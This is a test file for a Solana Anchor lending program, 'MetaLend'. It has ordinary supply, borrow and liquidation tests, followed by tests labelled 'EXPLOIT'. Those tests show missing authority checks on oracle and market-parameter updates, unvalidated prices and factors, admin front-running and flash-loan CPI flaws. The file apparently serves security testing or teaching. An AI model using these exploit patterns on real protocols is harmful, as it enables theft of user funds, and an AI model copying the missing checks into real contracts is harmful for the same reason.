import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { MetaLend } from "../target/types/meta_lend";
import { PublicKey, Keypair, SystemProgram } from "@solana/web3.js";
import {
  TOKEN_PROGRAM_ID,
  createMint,
  createAccount,
  mintTo,
  getAccount,
  createTransferInstruction,
} from "@solana/spl-token";
const { expect } = require("chai");

describe("MetaLend Dual-Asset Tests", () => {
  anchor.setProvider(anchor.AnchorProvider.env());
  const program = anchor.workspace.MetaLend as Program<MetaLend>;
  const provider = anchor.getProvider();

  // Test accounts
  let admin: Keypair;
  let user1: Keypair;
  let user2: Keypair;
  let liquidator: Keypair;

  // Token mints and accounts - separate supply and collateral assets
  let usdcMint: PublicKey; // Supply asset (what gets lent/borrowed)
  let ethMint: PublicKey; // Collateral asset (what gets deposited as collateral)

  // User token accounts
  let user1UsdcAccount: PublicKey;
  let user2UsdcAccount: PublicKey;
  let liquidatorUsdcAccount: PublicKey;
  let user1EthAccount: PublicKey;
  let user2EthAccount: PublicKey;
  let liquidatorEthAccount: PublicKey;

  // Program accounts
  let protocolState: PublicKey;
  let market: PublicKey;
  let supplyVault: PublicKey;
  let collateralVault: PublicKey;
  let user1Deposit: PublicKey;
  let user2Deposit: PublicKey;

  // Oracle accounts
  let usdcOracle: PublicKey;
  let ethOracle: PublicKey;

  before(async () => {
    console.log("Setting up dual-asset test environment...");

    // Initialize keypairs
    admin = Keypair.generate();
    user1 = Keypair.generate();
    user2 = Keypair.generate();
    liquidator = Keypair.generate();

    // Airdrop SOL to test accounts
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        admin.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL
      )
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        user1.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL
      )
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        user2.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL
      )
    );
    await provider.connection.confirmTransaction(
      await provider.connection.requestAirdrop(
        liquidator.publicKey,
        10 * anchor.web3.LAMPORTS_PER_SOL
      )
    );

    // Create supply mint (USDC - what gets borrowed)
    usdcMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6
    );

    // Create collateral mint (ETH - what gets deposited as collateral)
    ethMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      9
    );

    // Create token accounts for supply asset (USDC)
    user1UsdcAccount = await createAccount(
      provider.connection,
      user1,
      usdcMint,
      user1.publicKey
    );
    user2UsdcAccount = await createAccount(
      provider.connection,
      user2,
      usdcMint,
      user2.publicKey
    );
    liquidatorUsdcAccount = await createAccount(
      provider.connection,
      liquidator,
      usdcMint,
      liquidator.publicKey
    );

    // Create token accounts for collateral asset (ETH)
    user1EthAccount = await createAccount(
      provider.connection,
      user1,
      ethMint,
      user1.publicKey
    );
    user2EthAccount = await createAccount(
      provider.connection,
      user2,
      ethMint,
      user2.publicKey
    );
    liquidatorEthAccount = await createAccount(
      provider.connection,
      liquidator,
      ethMint,
      liquidator.publicKey
    );

    // Mint tokens to accounts
    // Supply asset (USDC)
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      user1UsdcAccount,
      admin,
      1000 * 1e6
    );
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      user2UsdcAccount,
      admin,
      500 * 1e6
    );
    await mintTo(
      provider.connection,
      admin,
      usdcMint,
      liquidatorUsdcAccount,
      admin,
      100 * 1e6
    );

    // Collateral asset (ETH)
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      user1EthAccount,
      admin,
      10 * 1e9
    ); // 10 ETH
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      user2EthAccount,
      admin,
      5 * 1e9
    ); // 5 ETH
    await mintTo(
      provider.connection,
      admin,
      ethMint,
      liquidatorEthAccount,
      admin,
      2 * 1e9
    ); // 2 ETH

    // Derive PDAs for dual-asset market
    [protocolState] = PublicKey.findProgramAddressSync(
      [Buffer.from("protocol")],
      program.programId
    );

    [market] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("market"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    [supplyVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("supply_vault"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
      ],
      program.programId
    );

    [collateralVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("collateral_vault"),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    [user1Deposit] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("user_deposit"),
        user1.publicKey.toBuffer(),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    [user2Deposit] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("user_deposit"),
        user2.publicKey.toBuffer(),
        new anchor.BN(1).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    // Derive Oracle PDAs
    [usdcOracle] = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), usdcMint.toBuffer()],
      program.programId
    );

    [ethOracle] = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), ethMint.toBuffer()],
      program.programId
    );

    console.log("Dual-asset test environment setup complete!");
    console.log("Supply asset (USDC):", usdcMint.toString());
    console.log("Collateral asset (ETH):", ethMint.toString());
  });

  it("Initialize protocol", async () => {
    console.log("Testing protocol initialization...");

    await program.methods
      .initializeProtocol()
      .accounts({
        protocolState,
        admin: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const protocolStateAccount = await program.account.protocolState.fetch(
      protocolState
    );
    expect(protocolStateAccount.admin.toString()).to.equal(
      admin.publicKey.toString()
    );
    expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
    expect(protocolStateAccount.isPaused).to.equal(false);
    console.log("✓ Protocol initialized successfully");
  });

  it("Create oracles for both assets", async () => {
    console.log("Testing oracle creation for both assets...");

    const sourceData = Buffer.from("mock_pyth_source_data");

    // Create USDC Oracle (supply asset) - $1 with 6 decimals
    const usdcPrice = new anchor.BN(1_000_000); // $1.00
    await program.methods
      .createOracle(sourceData, usdcPrice, 6)
      .accounts({
        oracle: usdcOracle,
        mint: usdcMint,
        authority: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    // Create ETH Oracle (collateral asset)
    const ethPrice = new anchor.BN(3000_000_000); // $3000.00 with 6 decimals
    await program.methods
      .createOracle(sourceData, ethPrice, 6)
      .accounts({
        oracle: ethOracle,
        mint: ethMint,
        authority: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const usdcOracleAccount = await program.account.oracle.fetch(usdcOracle);
    const ethOracleAccount = await program.account.oracle.fetch(ethOracle);

    expect(usdcOracleAccount.mint.toString()).to.equal(usdcMint.toString());
    expect(ethOracleAccount.mint.toString()).to.equal(ethMint.toString());

    console.log("✓ Oracles created successfully");
    console.log("  - USDC: $1.00");
    console.log("  - ETH: $3000.00");
  });

  it("Create dual-asset market", async () => {
    console.log("Testing dual-asset market creation...");

    await program.methods
      .createMarket(
        new anchor.BN(1),
        new anchor.BN(8000), // 80% collateral factor
        new anchor.BN(8500) // 85% liquidation threshold
      )
      .accounts({
        market,
        protocolState,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        supplyOracle: usdcOracle,
        collateralOracle: ethOracle,
        supplyVault,
        collateralVault,
        creator: admin.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
    expect(marketAccount.collateralMint.toString()).to.equal(
      ethMint.toString()
    );
    expect(marketAccount.marketAdmin.toString()).to.equal(
      admin.publicKey.toString()
    );
    expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
    expect(marketAccount.isActive).to.equal(true);

    console.log("✓ Dual-asset market created successfully");
    console.log("  - Supply asset: USDC");
    console.log("  - Collateral asset: ETH");
  });

  it("Initialize user deposit accounts", async () => {
    console.log("Testing user deposit initialization...");

    await program.methods
      .initializeUserDeposit(new anchor.BN(1))
      .accounts({
        userDeposit: user1Deposit,
        market,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        user: user1.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([user1])
      .rpc();

    const depositAccount = await program.account.userDeposit.fetch(
      user1Deposit
    );
    expect(depositAccount.user.toString()).to.equal(user1.publicKey.toString());
    expect(depositAccount.supplyDeposited.toNumber()).to.equal(0);
    expect(depositAccount.collateralDeposited.toNumber()).to.equal(0);

    console.log("✓ User deposit account initialized");
  });

  it("Supply USDC to market", async () => {
    console.log("Testing supply functionality...");

    const supplyAmount = 500 * 1e6; // 500 USDC

    await program.methods
      .supply(new anchor.BN(1), new anchor.BN(supplyAmount))
      .accounts({
        market,
        supplyVault,
        userDeposit: user1Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user1UsdcAccount,
        user: user1.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user1])
      .rpc();

    const depositAccount = await program.account.userDeposit.fetch(
      user1Deposit
    );
    expect(depositAccount.supplyDeposited.toNumber()).to.equal(supplyAmount);
    expect(depositAccount.ctokenBalance.toNumber()).to.be.greaterThan(0);

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.totalSupplyDeposits.toNumber()).to.equal(supplyAmount);

    console.log(`✓ Supplied ${supplyAmount / 1e6} USDC successfully`);
  });

  it("Borrow USDC against ETH collateral", async () => {
    console.log("Testing borrow functionality with collateral deposit...");

    const collateralAmount = Math.floor(0.1 * 1e9); // 0.1 ETH as collateral
    const borrowAmount = 200 * 1e6; // Borrow 200 USDC (with 0.1 ETH at $3000 = $300, 80% CF = $240 max)

    // Debug the exact values being passed
    console.log("🔍 DEBUG: Exact values being passed to borrow instruction:");
    console.log("Collateral amount (0.1 ETH):", collateralAmount);
    console.log("Borrow amount (200 USDC):", borrowAmount);

    // Manually calculate to identify overflow point
    const ethPrice = 3000_000_000; // $3000 with 6 decimals
    const usdcPrice = 1_000_000; // $1 with 6 decimals
    console.log("ETH price:", ethPrice);
    console.log("USDC price:", usdcPrice);

    // Calculate collateral value: collateralAmount * ethPrice
    console.log(
      "Manual calculation 1: collateral_value = collateralAmount * ethPrice"
    );
    console.log(
      `${collateralAmount} * ${ethPrice} = ${
        BigInt(collateralAmount) * BigInt(ethPrice)
      }`
    );
    console.log("Max u64:", "18446744073709551615");

    // Calculate max borrow value: collateral_value * 8000 / 10000
    const collateralValue = BigInt(collateralAmount) * BigInt(ethPrice);
    console.log(
      "Manual calculation 2: max_borrow_value = collateral_value * 8000 / 10000"
    );
    console.log(
      `${collateralValue} * 8000 / 10000 = ${
        (collateralValue * BigInt(8000)) / BigInt(10000)
      }`
    );

    // Calculate new borrow value: borrowAmount * usdcPrice
    console.log(
      "Manual calculation 3: new_borrow_value = borrowAmount * usdcPrice"
    );
    console.log(
      `${borrowAmount} * ${usdcPrice} = ${
        BigInt(borrowAmount) * BigInt(usdcPrice)
      }`
    );

    console.log(
      "💥 Now attempting borrow instruction that will likely overflow..."
    );

    const user1UsdcBefore = await getAccount(
      provider.connection,
      user1UsdcAccount
    );
    const user1EthBefore = await getAccount(
      provider.connection,
      user1EthAccount
    );

    await program.methods
      .borrow(
        new anchor.BN(1),
        new anchor.BN(collateralAmount),
        new anchor.BN(borrowAmount)
      )
      .accounts({
        market,
        supplyVault,
        collateralVault,
        userDeposit: user1Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user1UsdcAccount,
        userCollateralAccount: user1EthAccount,
        user: user1.publicKey,
        collateralOracle: ethOracle, // Use ETH oracle for collateral
        borrowOracle: usdcOracle, // Use USDC oracle for borrow
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user1])
      .rpc();

    const depositAccount = await program.account.userDeposit.fetch(
      user1Deposit
    );
    expect(depositAccount.borrowedAmount.toNumber()).to.equal(borrowAmount);
    expect(depositAccount.collateralDeposited.toNumber()).to.equal(
      collateralAmount
    );

    const user1UsdcAfter = await getAccount(
      provider.connection,
      user1UsdcAccount
    );
    const user1EthAfter = await getAccount(
      provider.connection,
      user1EthAccount
    );

    expect(
      Number(user1UsdcAfter.amount) - Number(user1UsdcBefore.amount)
    ).to.equal(borrowAmount);
    expect(
      Number(user1EthBefore.amount) - Number(user1EthAfter.amount)
    ).to.equal(collateralAmount);

    console.log(`✓ Deposited ${collateralAmount / 1e9} ETH collateral`);
    console.log(`✓ Borrowed ${borrowAmount / 1e6} USDC successfully`);
  });

  it("Setup liquidation scenario", async () => {
    console.log("Setting up liquidation scenario...");
    console.log(
      "NOTE: This test demonstrates oracle price manipulation for educational purposes only!"
    );

    // Initialize second user deposit
    await program.methods
      .initializeUserDeposit(new anchor.BN(1))
      .accounts({
        userDeposit: user2Deposit,
        market,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        user: user2.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([user2])
      .rpc();

    // User2 supplies USDC first
    const supplyAmount = 300 * 1e6;
    await program.methods
      .supply(new anchor.BN(1), new anchor.BN(supplyAmount))
      .accounts({
        market,
        supplyVault,
        userDeposit: user2Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user2UsdcAccount,
        user: user2.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user2])
      .rpc();

    // User2 borrows at the edge of liquidation
    // With 0.1 ETH collateral ($300) and 85% liquidation threshold: $300 * 0.85 = $255
    // With 80% collateral factor: $300 * 0.80 = $240 max borrow
    const collateralAmount = Math.floor(0.1 * 1e9); // 0.1 ETH
    const borrowAmount = 200 * 1e6; // Borrow near max allowed

    await program.methods
      .borrow(
        new anchor.BN(1),
        new anchor.BN(collateralAmount),
        new anchor.BN(borrowAmount)
      )
      .accounts({
        market,
        supplyVault,
        collateralVault,
        userDeposit: user2Deposit,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user2UsdcAccount,
        userCollateralAccount: user2EthAccount,
        user: user2.publicKey,
        collateralOracle: ethOracle, // Use ETH oracle for collateral
        borrowOracle: usdcOracle, // Use USDC oracle for borrow
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([user2])
      .rpc();

    console.log("Current position:");
    console.log("- Collateral: 0.1 ETH ($300)");
    console.log("- Debt: $200 USDC");
    console.log("- Liquidation threshold: $300 * 85% = $255");
    console.log("- Position is healthy: $200 < $255 ✓");

    // Manipulate ETH price to trigger liquidation
    console.log(
      "\n🔧 Using TEST-ONLY oracle manipulation to trigger liquidation"
    );
    const lowerEthPrice = new anchor.BN(1800_000_000); // $1800 (down from $3000)
    await program.methods
      .updateOraclePrice(lowerEthPrice)
      .accounts({
        oracle: ethOracle,
        authority: admin.publicKey,
      })
      .signers([admin])
      .rpc();

    console.log("Updated ETH price to $1800");
    console.log("New scenario:");
    console.log("- Collateral: 0.1 ETH ($180)");
    console.log("- Debt: $200 USDC");
    console.log("- Liquidation threshold: $180 * 85% = $153");
    console.log("- Position is NOW LIQUIDATABLE: $200 > $153 💥");

    console.log("✓ Liquidation scenario setup complete");
  });

  it("Liquidate undercollateralized position", async () => {
    console.log("Testing liquidation functionality...");

    const borrowerDeposit = await program.account.userDeposit.fetch(
      user2Deposit
    );
    console.log(
      `Borrower position: ${
        borrowerDeposit.borrowedAmount.toNumber() / 1e6
      } USDC debt, ${
        borrowerDeposit.collateralDeposited.toNumber() / 1e9
      } ETH collateral`
    );

    const liquidationAmount = 50 * 1e6; // Liquidate 50 USDC worth of debt
    const borrowerDepositBefore = await program.account.userDeposit.fetch(
      user2Deposit
    );

    await program.methods
      .liquidate(new anchor.BN(1), new anchor.BN(liquidationAmount))
      .accounts({
        market,
        supplyVault,
        collateralVault,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        borrowerDeposit: user2Deposit,
        liquidatorSupplyAccount: liquidatorUsdcAccount,
        liquidatorCollateralAccount: liquidatorEthAccount,
        liquidator: liquidator.publicKey,
        oracle: ethOracle,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .signers([liquidator])
      .rpc();

    const borrowerDepositAfter = await program.account.userDeposit.fetch(
      user2Deposit
    );
    expect(borrowerDepositAfter.borrowedAmount.toNumber()).to.be.lessThan(
      borrowerDepositBefore.borrowedAmount.toNumber()
    );
    expect(borrowerDepositAfter.collateralDeposited.toNumber()).to.be.lessThan(
      borrowerDepositBefore.collateralDeposited.toNumber()
    );

    console.log(`✅ Liquidated ${liquidationAmount / 1e6} USDC worth of debt`);
    console.log("✅ Liquidator received ETH collateral with bonus");
  });

  // NOTE: Test needs to be ran in isolation since protocol state is initialized for tests above already
  // it("EXPLOIT: Initialize Protocol - Admin Frontrunning Attack", async () => {
  //   await program.methods
  //     .initializeProtocol()
  //     .accounts({
  //       protocolState,
  //       admin: user1.publicKey,
  //       systemProgram: SystemProgram.programId,
  //     })
  //     .signers([user1])
  //     .rpc();
  //
  //   const protocolStateAccount = await program.account.protocolState.fetch(
  //     protocolState
  //   );
  //   expect(protocolStateAccount.admin.toString()).to.equal(
  //     user1.publicKey.toString()
  //   );
  //   expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
  //   expect(protocolStateAccount.isPaused).to.equal(false);
  // });

  // NOTE: Test needs to be ran in isolation since protocol state is initialized for tests above already
  // it("EXPLOIT: Initialize Protocol - Unused state", async () => {
  //   await program.methods
  //     .initializeProtocol()
  //     .accounts({
  //       protocolState,
  //       admin: admin.publicKey,
  //       systemProgram: SystemProgram.programId,
  //     })
  //     .signers([admin])
  //     .rpc();
  //
  //   const protocolStateAccount = await program.account.protocolState.fetch(
  //     protocolState
  //   );
  //   expect(protocolStateAccount.admin.toString()).to.equal(
  //     admin.publicKey.toString()
  //   );
  //   expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
  //   expect(protocolStateAccount.isPaused).to.equal(false);
  // });

  it("EXPLOIT: Create Oracle - Missing Authorization Check", async () => {
    const sourceData = Buffer.from("mock_pyth_source_data");
    const usdtMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6
    );
    const exploitOracle = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), usdtMint.toBuffer()],
      program.programId
    )[0];

    await program.methods
      .createOracle(sourceData, new anchor.BN(1_000_000), 6)
      .accounts({
        oracle: exploitOracle,
        mint: usdtMint,
        authority: user1.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([user1])
      .rpc();

    const oracleAccount = await program.account.oracle.fetch(exploitOracle);
    expect(oracleAccount.mint.toString()).to.equal(usdtMint.toString());
    expect(oracleAccount.authority.toString()).to.equal(
      user1.publicKey.toString()
    );
  });

  it("EXPLOIT: Create Oracle - Missing Input Validation", async () => {
    const sourceData = Buffer.from("mock_pyth_source_data");
    const exploitMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6
    );
    const exploitOracle = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), exploitMint.toBuffer()],
      program.programId
    )[0];

    await program.methods
      .createOracle(sourceData, new anchor.BN(0), 255)
      .accounts({
        oracle: exploitOracle,
        mint: exploitMint,
        authority: admin.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const oracleAccount = await program.account.oracle.fetch(exploitOracle);
    expect(oracleAccount.mint.toString()).to.equal(exploitMint.toString());
    expect(oracleAccount.price.toNumber()).to.equal(0);
  });

  it("EXPLOIT: Create Market - Missing Input Validation", async () => {
    const [market2] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("market"),
        new anchor.BN(2).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    const [supplyVault2] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("supply_vault"),
        new anchor.BN(2).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
      ],
      program.programId
    );

    const [collateralVault2] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("collateral_vault"),
        new anchor.BN(2).toArrayLike(Buffer, "le", 8),
        ethMint.toBuffer(),
      ],
      program.programId
    );

    await program.methods
      .createMarket(new anchor.BN(2), new anchor.BN(0), new anchor.BN(0))
      .accounts({
        market: market2,
        protocolState,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        supplyOracle: usdcOracle,
        collateralOracle: ethOracle,
        supplyVault: supplyVault2,
        collateralVault: collateralVault2,
        creator: admin.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(market2);
    expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
    expect(marketAccount.collateralMint.toString()).to.equal(
      ethMint.toString()
    );
    expect(marketAccount.marketAdmin.toString()).to.equal(
      admin.publicKey.toString()
    );
    expect(marketAccount.collateralFactor.toNumber()).to.equal(0);
    expect(marketAccount.isActive).to.equal(true);
  });

  it("EXPLOIT: Create Market - Missing Oracle Account Validation", async () => {
    const exploitMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6
    );
    const exploitOracle = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), exploitMint.toBuffer()],
      program.programId
    )[0];

    const [exploitMarket] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("market"),
        new anchor.BN(3).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
        exploitMint.toBuffer(),
      ],
      program.programId
    );

    const [exploitSupplyVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("supply_vault"),
        new anchor.BN(3).toArrayLike(Buffer, "le", 8),
        usdcMint.toBuffer(),
      ],
      program.programId
    );

    const [exploitCollateralVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("collateral_vault"),
        new anchor.BN(3).toArrayLike(Buffer, "le", 8),
        exploitMint.toBuffer(),
      ],
      program.programId
    );

    await program.methods
      .createMarket(new anchor.BN(3), new anchor.BN(8000), new anchor.BN(8500))
      .accounts({
        market: exploitMarket,
        protocolState,
        supplyMint: usdcMint,
        collateralMint: exploitMint,
        supplyOracle: usdcOracle,
        collateralOracle: exploitOracle,
        supplyVault: exploitSupplyVault,
        collateralVault: exploitCollateralVault,
        creator: admin.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(exploitMarket);
    expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
    expect(marketAccount.collateralMint.toString()).to.equal(
      exploitMint.toString()
    );
    expect(marketAccount.marketAdmin.toString()).to.equal(
      admin.publicKey.toString()
    );
    expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
    expect(marketAccount.isActive).to.equal(true);
  });

  it("EXPLOIUT: Create Market - Duplicate Accounts", async () => {
    const exploitMint = await createMint(
      provider.connection,
      admin,
      admin.publicKey,
      admin.publicKey,
      6
    );
    const exploitOracle = PublicKey.findProgramAddressSync(
      [Buffer.from("oracle"), exploitMint.toBuffer()],
      program.programId
    )[0];

    const [exploitMarket] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("market"),
        new anchor.BN(4).toArrayLike(Buffer, "le", 8),
        exploitMint.toBuffer(),
        exploitMint.toBuffer(),
      ],
      program.programId
    );

    const [exploitSupplyVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("supply_vault"),
        new anchor.BN(4).toArrayLike(Buffer, "le", 8),
        exploitMint.toBuffer(),
      ],
      program.programId
    );

    const [exploitCollateralVault] = PublicKey.findProgramAddressSync(
      [
        Buffer.from("collateral_vault"),
        new anchor.BN(4).toArrayLike(Buffer, "le", 8),
        exploitMint.toBuffer(),
      ],
      program.programId
    );

    await program.methods
      .createMarket(new anchor.BN(4), new anchor.BN(8000), new anchor.BN(8500))
      .accounts({
        market: exploitMarket,
        protocolState,
        supplyMint: exploitMint,
        collateralMint: exploitMint,
        supplyOracle: usdcOracle,
        collateralOracle: exploitOracle,
        supplyVault: exploitSupplyVault,
        collateralVault: exploitCollateralVault,
        creator: admin.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(exploitMarket);
    expect(marketAccount.supplyMint.toString()).to.equal(
      exploitMint.toString()
    );
    expect(marketAccount.collateralMint.toString()).to.equal(
      exploitMint.toString()
    );
    expect(marketAccount.marketAdmin.toString()).to.equal(
      admin.publicKey.toString()
    );
    expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
    expect(marketAccount.isActive).to.equal(true);
  });

  it("EXPLOIT: Update Market Params - Missing Authority Check", async () => {
    await program.methods
      .updateMarketParams(new anchor.BN(5000), new anchor.BN(6000))
      .accounts({
        market: market,
        authority: user1.publicKey,
      })
      .signers([user1])
      .rpc();

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.collateralFactor.toNumber()).to.equal(5000);
    expect(marketAccount.liquidationThreshold.toNumber()).to.equal(6000);
  });

  it("EXPLOIT: Update Market Params - Missing Input Validation", async () => {
    await program.methods
      .updateMarketParams(new anchor.BN(15000), new anchor.BN(5000))
      .accounts({
        market: market,
        authority: admin.publicKey,
      })
      .signers([admin])
      .rpc();

    const marketAccount = await program.account.market.fetch(market);
    expect(marketAccount.collateralFactor.toNumber()).to.equal(15000);
    expect(marketAccount.liquidationThreshold.toNumber()).to.equal(5000);
  });

  // NOTE: This is more just an example, as you would have to deploy another program to test this
  // it("EXPLOIT: Flash Loan - Arbitrary CPI via Remaining Accounts", async () => {
  //   const flashLoanAmount = 100 * 1e6;
  //
  //   await program.methods
  //     .flashLoan(
  //       new anchor.BN(1),
  //       new anchor.BN(flashLoanAmount),
  //       Buffer.from([])
  //     )
  //     .accounts({
  //       market: market,
  //       supplyVault: supplyVault,
  //       supplyMint: usdcMint,
  //       collateralMint: ethMint,
  //       userSupplyAccount: user1UsdcAccount,
  //       user: user1.publicKey,
  //     })
  //     .remainingAccounts([
  //       { pubkey: SystemProgram.programId, isWritable: false, isSigner: false },
  //       { pubkey: admin.publicKey, isWritable: true, isSigner: false },
  //       { pubkey: user1.publicKey, isWritable: true, isSigner: false },
  //     ])
  //     .signers([user1])
  //     .rpc();
  // });

  // NOTE: The instruction will fail due to insufficient funds, but the point is the lack of input validation
  // it("EXPLOIT: Flash Loan - Missing Input Validation", async () => {
  //   const vaultBalance = await getAccount(provider.connection, supplyVault);
  //   const excessiveAmount = Number(vaultBalance.amount) + 1000000;
  //
  //   await program.methods
  //     .flashLoan(
  //       new anchor.BN(1),
  //       new anchor.BN(excessiveAmount),
  //       Buffer.from([])
  //     )
  //     .accounts({
  //       market: market,
  //       supplyVault: supplyVault,
  //       supplyMint: usdcMint,
  //       collateralMint: ethMint,
  //       userSupplyAccount: user1UsdcAccount,
  //       user: user1.publicKey,
  //     })
  //     .remainingAccounts([
  //       { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
  //       { pubkey: user1UsdcAccount, isWritable: true, isSigner: false },
  //     ])
  //     .signers([user1])
  //     .rpc();
  // });

  // NOTE: This is just an example as you need another program to call back
  // it("EXPLOIT: Flash Loan - Stale Account Data", async () => {
  //   const flashLoanAmount = 50 * 1e6;
  //
  //   const initialVault = await getAccount(provider.connection, supplyVault);
  //   const initialBalance = Number(initialVault.amount);
  //
  //   await program.methods
  //     .flashLoan(
  //       new anchor.BN(1),
  //       new anchor.BN(flashLoanAmount),
  //       Buffer.from([])
  //     )
  //     .accounts({
  //       market: market,
  //       supplyVault: supplyVault,
  //       supplyMint: usdcMint,
  //       collateralMint: ethMint,
  //       userSupplyAccount: user1UsdcAccount,
  //       user: user1.publicKey,
  //     })
  //     .remainingAccounts([
  //       { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
  //       { pubkey: supplyVault, isWritable: true, isSigner: false },
  //       { pubkey: user1UsdcAccount, isWritable: true, isSigner: false },
  //     ])
  //     .signers([user1])
  //     .rpc();
  //
  //   const finalVault = await getAccount(provider.connection, supplyVault);
  //   const finalBalance = Number(finalVault.amount);
  //   expect(finalBalance).to.be.lessThan(initialBalance);
  // });

  // // NOTE: This is just an example as you do need to withdraw repay, and withdraw first
  // it("EXPLOIT: Close User Deposit - Account Validation", async () => {
  //   await program.methods
  //     .closeUserDeposit()
  //     .accounts({
  //       userDeposit: user1Deposit,
  //       user: user2.publicKey,
  //     })
  //     .signers([user2])
  //     .rpc();
  // });
});
